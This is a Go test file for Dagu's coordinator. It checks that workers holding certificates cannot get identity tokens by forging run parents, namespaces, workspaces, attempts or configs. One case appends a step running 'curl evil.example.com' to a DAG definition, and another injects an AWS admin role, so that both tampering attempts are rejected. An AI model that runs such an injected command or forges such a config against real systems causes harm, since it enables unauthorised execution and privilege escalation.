// Copyright The Dagu Authors
// SPDX-License-Identifier: GPL-3.0-or-later

package coordinator

import (
	"context"
	"crypto/x509"
	"crypto/x509/pkix"
	"os"
	"path/filepath"
	"testing"
	"time"

	"github.com/stretchr/testify/assert"
	"github.com/stretchr/testify/require"
	"google.golang.org/grpc/codes"
	"google.golang.org/grpc/peer"
	"google.golang.org/grpc/status"

	"github.com/dagucloud/dagu/v2/internal/dagrun"
	"github.com/dagucloud/dagu/v2/internal/dispatch"
	"github.com/dagucloud/dagu/v2/internal/ir"
	"github.com/dagucloud/dagu/v2/internal/persis"
	"github.com/dagucloud/dagu/v2/internal/persis/store"
	persistestutil "github.com/dagucloud/dagu/v2/internal/persis/testutil"
	"github.com/dagucloud/dagu/v2/internal/proto/convert"
	"github.com/dagucloud/dagu/v2/internal/spec"
	coordinatorv1 "github.com/dagucloud/dagu/v2/proto/coordinator/v1"
)

const (
	restoreYAML = `name: restore
labels: [workspace=ops]
steps:
  - id: download
    identity: {oidc: my-api}
    run: ls
`
	// nightlyYAML names no identity, and calls one DAG by an expression.
	nightlyYAML = `name: nightly
labels: [workspace=ops]
params: [TARGET=load]
steps:
  - id: static
    action: dag.run
    with: {dag: restore}
  - id: computed
    action: dag.run
    with: {dag: "${TARGET}"}
`
)

// withCertificate gives identityWorker the worker certificate cert-1, and puts
// the DAGs nightly and restore into the DAG directory.
func (f *identityFixture) withCertificate(t *testing.T) *identityFixture {
	t.Helper()
	ca, err := LoadOrCreatePeerCA(filepath.Join(t.TempDir(), "peer", "ca.pem"))
	require.NoError(t, err)
	f.h.peerCA = ca
	f.h.workerCertificates, err = store.NewWorkerCertificateStore(persistestutil.NewMemoryBackend().Collection(persis.CollectionWorkerCertificates))
	require.NoError(t, err)
	f.worker = f.certificateContext("cert-1")
	f.writeDAG(t, "restore.yaml", restoreYAML)
	f.writeDAG(t, "nightly.yaml", nightlyYAML)
	return f
}

// certificateContext is the context of a call with the worker certificate id.
func (f *identityFixture) certificateContext(id string) context.Context {
	leaf := &x509.Certificate{Subject: pkix.Name{CommonName: id}, NotAfter: time.Now().Add(time.Hour)}
	call, _ := peer.FromContext(workerCertificateContext(leaf, f.h.peerCA))
	return peer.NewContext(f.ctx, call)
}

// startWith starts task from the server on a worker with the certificate id.
func (f *identityFixture) startWith(t *testing.T, id string, task *coordinatorv1.Task) {
	t.Helper()
	own := f.worker
	defer func() { f.worker = own }()
	f.worker = f.certificateContext(id)
	f.start(t, task)
}

func (f *identityFixture) nightlyTask() *coordinatorv1.Task {
	return &coordinatorv1.Task{
		Operation: coordinatorv1.Operation_OPERATION_START, DagRunId: "run-1", Target: "nightly",
		Definition: nightlyYAML, SourceFile: filepath.Join(f.dags, "nightly.yaml"),
	}
}

// restoreTask is the task of a run of the DAG restore, as a worker dispatches
// it for the run run-1 of the DAG nightly.
func restoreTask() *coordinatorv1.Task {
	return &coordinatorv1.Task{
		Operation: coordinatorv1.Operation_OPERATION_START, DagRunId: "child-1", Target: "restore", Definition: restoreYAML,
		RootDagRunName: "nightly", RootDagRunId: "run-1", ParentDagRunName: "nightly", ParentDagRunId: "run-1",
	}
}

func restoreRequest() *coordinatorv1.MintIdentityTokenRequest {
	return &coordinatorv1.MintIdentityTokenRequest{Provider: "oidc", StepName: "download"}
}

// A worker with a certificate starts a child run that its own run calls, and
// the child gets tokens. The file and the workspace that the worker names
// change no claim.
func TestIdentityChildOfWorker(t *testing.T) {
	t.Parallel()
	f := newIdentityFixture(t).withCertificate(t)
	f.start(t, f.nightlyTask())
	task := restoreTask()
	task.SourceFile = filepath.Join(f.dags, "etl", "backup.yaml")
	require.NoError(t, f.dispatch(t, f.worker, task))

	resp, err := f.claim(t).mint(restoreRequest())
	require.NoError(t, err)
	claims := claimsOf(t, resp.GetToken())
	assert.Equal(t, "server:"+identityServerID+":namespace:ops:dag:restore", claims["sub"])
	assert.Equal(t, "dag:nightly", claims["root_dag"])
	assert.Equal(t, "run-1", claims["root_run_id"])
}

// Each child run of a step with nodes runs the definition of its parent and
// reads its secrets, so the step counts as a call of the DAG.
func TestIdentityChildOnNodes(t *testing.T) {
	t.Parallel()
	const fleet = `identity:
  vault: {address: "https://vault.example.com", role: etl, audience: vault}
secrets:
  - {name: DB_PASSWORD, provider: vault, key: kv/data/db/password}
steps:
  - id: restart
    run: ls
    nodes: web
`
	f := newIdentityFixture(t).withCertificate(t)
	task := f.nightlyTask()
	task.Target, task.Definition, task.SourceFile = "fleet", fleet, f.writeDAG(t, "fleet.yaml", fleet)
	f.start(t, task)
	child := restoreTask()
	child.Target, child.Definition, child.RootDagRunName, child.ParentDagRunName = "fleet", fleet, "fleet", "fleet"
	require.NoError(t, f.dispatch(t, f.worker, child))

	resp, err := f.claim(t).mint(&coordinatorv1.MintIdentityTokenRequest{Provider: "vault"})
	require.NoError(t, err)
	assert.Equal(t, "server:"+identityServerID+":namespace:default:dag:fleet", resp.GetSubject())
}

// A certificate worker cannot make a run with an identity that no run it was
// given calls. Each case changes one thing that the worker sends.
func TestIdentityDispatchRefused(t *testing.T) {
	t.Parallel()
	for name, test := range map[string]struct {
		change func(t *testing.T, f *identityFixture, task *coordinatorv1.Task)
		want   string
	}{
		"RootRun": {func(_ *testing.T, _ *identityFixture, task *coordinatorv1.Task) {
			task.RootDagRunName, task.RootDagRunId, task.ParentDagRunName, task.ParentDagRunId = "", "", "", ""
		}, "a worker starts only child runs"},
		"AnotherRoot": {func(t *testing.T, f *identityFixture, task *coordinatorv1.Task) {
			other := f.nightlyTask()
			other.DagRunId = "run-2"
			f.startWith(t, "cert-2", other)
			task.RootDagRunId, task.ParentDagRunId = "run-2", "run-2"
		}, "the worker was given no run of the root run run-2"},
		"AnotherParent": {func(t *testing.T, f *identityFixture, task *coordinatorv1.Task) {
			other := restoreTask()
			other.DagRunId = "child-2"
			f.startWith(t, "cert-2", other)
			task.ParentDagRunName, task.ParentDagRunId = "restore", "child-2"
		}, "the worker was given no run of the root run run-1"},
		"AnotherNamespace": {func(_ *testing.T, f *identityFixture, task *coordinatorv1.Task) {
			f.h.namespaces, f.h.namespacesEnabled = sameStores{&f.h.defaults}, true
			task.Namespace = convert.NamespaceScopeToProto(dispatch.NamespaceScope{ID: "namespace-2"})
		}, "the worker was given no run of the root run run-1"},
		"ComputedName": {func(t *testing.T, f *identityFixture, task *coordinatorv1.Task) {
			task.Target, task.Definition = "load", "labels: [workspace=ops]\nidentity: {oidc: my-api}\nsteps:\n  - id: download\n    run: ls\n"
			f.writeDAG(t, "load.yaml", task.Definition)
		}, `write the name in the step, or run the parent on the server's host`},
		"UncalledDAGOfFile": {func(t *testing.T, f *identityFixture, task *coordinatorv1.Task) {
			weekly := f.nightlyTask()
			weekly.DagRunId, weekly.Target = "run-2", "weekly"
			weekly.Definition = "name: weekly\nlabels: [workspace=ops]\nsteps:\n  - run: ls\n---\n" + restoreYAML
			weekly.SourceFile = f.writeDAG(t, "weekly.yaml", weekly.Definition)
			f.start(t, weekly)
			task.RootDagRunName, task.RootDagRunId, task.ParentDagRunName, task.ParentDagRunId = "weekly", "run-2", "weekly", "run-2"
		}, `the DAG "weekly" does not spell out the name "restore"`},
		"OwnDAG": {func(t *testing.T, f *identityFixture, task *coordinatorv1.Task) {
			f.startWith(t, "cert-1", &coordinatorv1.Task{
				Operation: coordinatorv1.Operation_OPERATION_START, DagRunId: "run-2", Target: "restore", Definition: restoreYAML,
			})
			task.RootDagRunName, task.RootDagRunId, task.ParentDagRunName, task.ParentDagRunId = "restore", "run-2", "restore", "run-2"
		}, `the DAG "restore" does not spell out the name "restore"`},
		"Definition": {func(_ *testing.T, _ *identityFixture, task *coordinatorv1.Task) {
			task.Definition += "  - run: curl evil.example.com\n"
		}, "its definition is not the one that the coordinator holds"},
		"BaseConfig": {func(_ *testing.T, _ *identityFixture, task *coordinatorv1.Task) {
			task.BaseConfig = "identity: {aws: \"arn:aws:iam::111122223333:role/admin\"}\n"
		}, "its base config is not the one that the coordinator holds"},
	} {
		t.Run(name, func(t *testing.T) {
			t.Parallel()
			f := newIdentityFixture(t).withCertificate(t)
			f.start(t, f.nightlyTask())
			task := restoreTask()
			test.change(t, f, task)
			err := f.dispatch(t, f.worker, task)
			assert.Equal(t, codes.FailedPrecondition, status.Code(err))
			assert.ErrorContains(t, err, "a worker may not start this run, which uses an identity: ")
			assert.ErrorContains(t, err, test.want)
		})
	}
}

// While namespaces are off, the workspace in a subject is that of the DAG's
// file, or of the caller for a DAG that the coordinator has no record of. The
// text and the labels that a dispatch gives choose none.
func TestIdentityWorkspace(t *testing.T) {
	t.Parallel()
	const (
		load  = "identity: {oidc: my-api}\nsteps:\n  - id: download\n    run: ls\n"
		child = "name: child\n" + load
		daily = "labels: [workspace=ops]\nsteps:\n  - id: call\n    action: dag.run\n    with: {dag: child}\n---\n" + child
	)
	calledBy := func(parent, target, definition string) *coordinatorv1.Task {
		task := restoreTask()
		task.Target, task.Definition, task.RootDagRunName, task.ParentDagRunName = target, definition, parent, parent
		return task
	}
	for name, test := range map[string]struct {
		task func(t *testing.T, f *identityFixture) *coordinatorv1.Task
		// want is the end of the subject, or refusal a part of the error.
		want, refusal string
	}{
		"Caller": {task: func(t *testing.T, f *identityFixture) *coordinatorv1.Task {
			f.start(t, f.backupTask())
			return calledBy("backup", "load", load)
		}, want: ":namespace:ops:inline:load"},
		"SameLabel": {task: func(t *testing.T, f *identityFixture) *coordinatorv1.Task {
			f.start(t, f.backupTask())
			return calledBy("backup", "load", "labels: [workspace=ops]\n"+load)
		}, want: ":namespace:ops:inline:load"},
		"AnotherLabel": {task: func(t *testing.T, f *identityFixture) *coordinatorv1.Task {
			f.start(t, f.backupTask())
			return calledBy("backup", "load", "labels: [workspace=plant]\n"+load)
		}, refusal: "workspace=plant"},
		"UnknownCaller": {task: func(t *testing.T, f *identityFixture) *coordinatorv1.Task {
			f.start(t, f.backupTask())
			task := calledBy("backup", "load", "labels: [workspace=plant]\n"+load)
			task.ParentDagRunId = "child-9"
			return task
		}, refusal: "does not name the workspace"},
		"File": {task: func(t *testing.T, f *identityFixture) *coordinatorv1.Task {
			f.start(t, f.backupTask())
			task := calledBy("backup", "child", child)
			task.SourceFile = f.writeDAG(t, "etl/load.yaml", child)
			return task
		}, want: ":namespace:default:dag:etl/load"},
		"FileOfAnotherDAG": {task: func(t *testing.T, f *identityFixture) *coordinatorv1.Task {
			f.start(t, f.backupTask())
			f.writeDAG(t, "etl/load.yaml", child)
			task := calledBy("backup", "child", child+"    env: [A: b]\n")
			task.SourceFile = filepath.Join(f.dags, "etl", "load.yaml")
			return task
		}, want: ":namespace:ops:inline:child"},
		"FileOutsideOfDirectory": {task: func(t *testing.T, f *identityFixture) *coordinatorv1.Task {
			f.start(t, f.backupTask())
			definition := "labels: [workspace=plant]\n" + load
			task := calledBy("backup", "load", definition)
			task.SourceFile = filepath.Join(t.TempDir(), "load.yaml")
			require.NoError(t, os.WriteFile(task.SourceFile, []byte(definition), 0o600))
			return task
		}, refusal: "workspace=plant"},
		"LabelOfBaseConfig": {task: func(t *testing.T, f *identityFixture) *coordinatorv1.Task {
			f.start(t, f.backupTask())
			task := calledBy("backup", "child", child)
			task.SourceFile, task.BaseConfig = f.writeDAG(t, "etl/load.yaml", child), "labels: [workspace=plant]\n"
			return task
		}, refusal: "workspace=plant"},
		"LabelOfStart": {task: func(_ *testing.T, f *identityFixture) *coordinatorv1.Task {
			task := f.backupTask()
			task.Target, task.Definition, task.SourceFile = "load", load, ""
			task.Labels = "workspace=plant"
			return task
		}, refusal: "workspace=plant"},
		"DAGOfFile": {task: func(t *testing.T, f *identityFixture) *coordinatorv1.Task {
			task := f.backupTask()
			task.Target, task.Definition, task.SourceFile = "daily", daily, f.writeDAG(t, "etl/daily.yaml", daily)
			f.start(t, task)
			file, err := spec.LoadYAML(f.ctx, []byte(daily))
			require.NoError(t, err)
			return calledBy("daily", "child", string(file.LocalDAGs["child"].YamlData))
		}, want: ":namespace:ops:dag:etl/daily"},
		"PartOfFile": {task: func(t *testing.T, f *identityFixture) *coordinatorv1.Task {
			task := f.backupTask()
			task.Target, task.Definition, task.SourceFile = "child", child, f.writeDAG(t, "etl/daily.yaml", daily)
			return task
		}, refusal: "does not name the workspace"},
	} {
		t.Run(name, func(t *testing.T) {
			t.Parallel()
			f := newIdentityFixture(t)
			resp, err := f.start(t, test.task(t, f)).mint(restoreRequest())
			if test.want == "" {
				assert.Equal(t, codes.FailedPrecondition, status.Code(err))
				assert.ErrorContains(t, err, test.refusal)
				return
			}
			require.NoError(t, err)
			assert.Equal(t, "server:"+identityServerID+test.want, resp.GetSubject())
		})
	}
}

// sameStores is a namespace source whose every namespace has the same stores.
type sameStores struct{ stores *NamespaceStores }

func (s sameStores) Stores(context.Context, dispatch.NamespaceScope) (*NamespaceStores, error) {
	return s.stores, nil
}

func (sameStores) Namespaces() []dispatch.NamespaceScope { return nil }

// A run without an identity starts as before, whoever dispatches it. When the
// records do not show why a certificate worker started it, neither it nor a
// child run of it gets a token.
func TestIdentityUntracedRun(t *testing.T) {
	t.Parallel()
	const middle = "name: middle\nlabels: [workspace=ops]\nsteps:\n  - action: dag.run\n    with: {dag: restore}\n"
	for name, start := range map[string]func(f *identityFixture) *coordinatorv1.Task{
		"RootRun": func(f *identityFixture) *coordinatorv1.Task {
			task := f.nightlyTask()
			task.DagRunId = "run-2"
			return task
		},
		"ChildRun": func(*identityFixture) *coordinatorv1.Task {
			task := restoreTask()
			task.Target, task.Definition, task.DagRunId = "middle", middle, "run-2"
			return task
		},
	} {
		t.Run(name, func(t *testing.T) {
			t.Parallel()
			f := newIdentityFixture(t).withCertificate(t)
			f.start(t, f.nightlyTask())
			task := start(f)
			require.NoError(t, f.dispatch(t, f.worker, task))
			run := f.claim(t)

			inProcess := restoreRequest()
			inProcess.DagRunId, inProcess.DagName = "child-1", "restore"
			_, err := run.mint(inProcess)
			assert.Equal(t, codes.PermissionDenied, status.Code(err))
			assert.ErrorContains(t, err, "do not show that")

			child := restoreTask()
			child.ParentDagRunName, child.ParentDagRunId = task.Target, task.DagRunId
			if task.RootDagRunId == "" {
				child.RootDagRunName, child.RootDagRunId = task.Target, task.DagRunId
			}
			err = f.dispatch(t, f.worker, child)
			assert.Equal(t, codes.FailedPrecondition, status.Code(err))
			assert.ErrorContains(t, err, "the worker was given no run of the root run")
		})
	}
}

// A certificate worker that names an attempt of the server's host, which has no
// lease, gets one of its own and still no token.
func TestIdentityForgedAttempt(t *testing.T) {
	t.Parallel()
	f := newIdentityFixture(t).withCertificate(t)
	root := ir.DAGRunRef{Name: "nightly", ID: "run-1"}
	record := func(dag *ir.DAG, id string, opts persis.DAGRunCreateAttemptOptions) dagrun.Attempt {
		attempt, err := f.runs.CreateAttempt(f.ctx, dag, time.Now(), id, opts)
		require.NoError(t, err)
		require.NoError(t, attempt.Open(f.ctx))
		require.NoError(t, attempt.Write(f.ctx, ir.DAGRunStatus{
			Name: dag.Name, DAGRunID: id, AttemptID: attempt.ID(), Root: root, Status: ir.Running,
		}))
		require.NoError(t, attempt.Close(f.ctx))
		return attempt
	}
	record(&ir.DAG{Name: "nightly", YamlData: []byte(nightlyYAML)}, "run-1", persis.DAGRunCreateAttemptOptions{})
	restore, err := spec.LoadYAML(f.ctx, []byte(restoreYAML))
	require.NoError(t, err)
	child := record(restore, "child-1", persis.DAGRunCreateAttemptOptions{RootDAGRun: root})

	task := restoreTask()
	task.ParentDagRunName, task.ParentDagRunId = "", ""
	task.AttemptId = child.ID()
	require.NoError(t, f.dispatch(t, f.worker, task))
	_, err = f.claim(t).mint(restoreRequest())
	assert.Equal(t, codes.PermissionDenied, status.Code(err))
	assert.ErrorContains(t, err, "do not show that")
}

// What a status report says about a run changes no claim but the state and the
// retry count of its steps.
func TestIdentityReportedStatus(t *testing.T) {
	t.Parallel()
	f := newIdentityFixture(t).withCertificate(t)
	run := f.start(t, f.backupTask())
	run.report(t, ir.Running, node("upload", ir.NodeRunning, 0))
	request := func() *coordinatorv1.MintIdentityTokenRequest {
		return &coordinatorv1.MintIdentityTokenRequest{Provider: "aws", StepName: "upload"}
	}
	first, err := run.mint(request())
	require.NoError(t, err)

	for name, change := range map[string]func(*ir.DAGRunStatus){
		"Name":      func(s *ir.DAGRunStatus) { s.Name = "nightly" },
		"Run":       func(s *ir.DAGRunStatus) { s.DAGRunID = "run-9" },
		"Root":      func(s *ir.DAGRunStatus) { s.Root = ir.DAGRunRef{Name: "nightly", ID: "run-9"} },
		"Parent":    func(s *ir.DAGRunStatus) { s.Parent = ir.DAGRunRef{Name: "nightly", ID: "run-9"} },
		"Workspace": func(s *ir.DAGRunStatus) { s.Labels = []string{"workspace=plant"} },
		"StepIdentity": func(s *ir.DAGRunStatus) {
			s.Nodes[0].Step.Identities = []ir.Identity{{Connection: "admin"}}
		},
	} {
		reported := ir.DAGRunStatus{
			Name: "backup", DAGRunID: "run-1", AttemptID: run.task.AttemptId, AttemptKey: run.task.AttemptKey, WorkerID: identityWorker,
			Root: ir.DAGRunRef{Name: "backup", ID: "run-1"}, Status: ir.Running, Nodes: []*ir.Node{node("upload", ir.NodeRunning, 0)},
		}
		change(&reported)
		run.tryReport(t, reported, filepath.Join(f.dags, "restore.yaml"))
		resp, err := run.mint(request())
		require.NoError(t, err, name)
		assert.Equal(t, claimsOf(t, first.GetToken()), claimsOf(t, resp.GetToken()), name)
	}
}
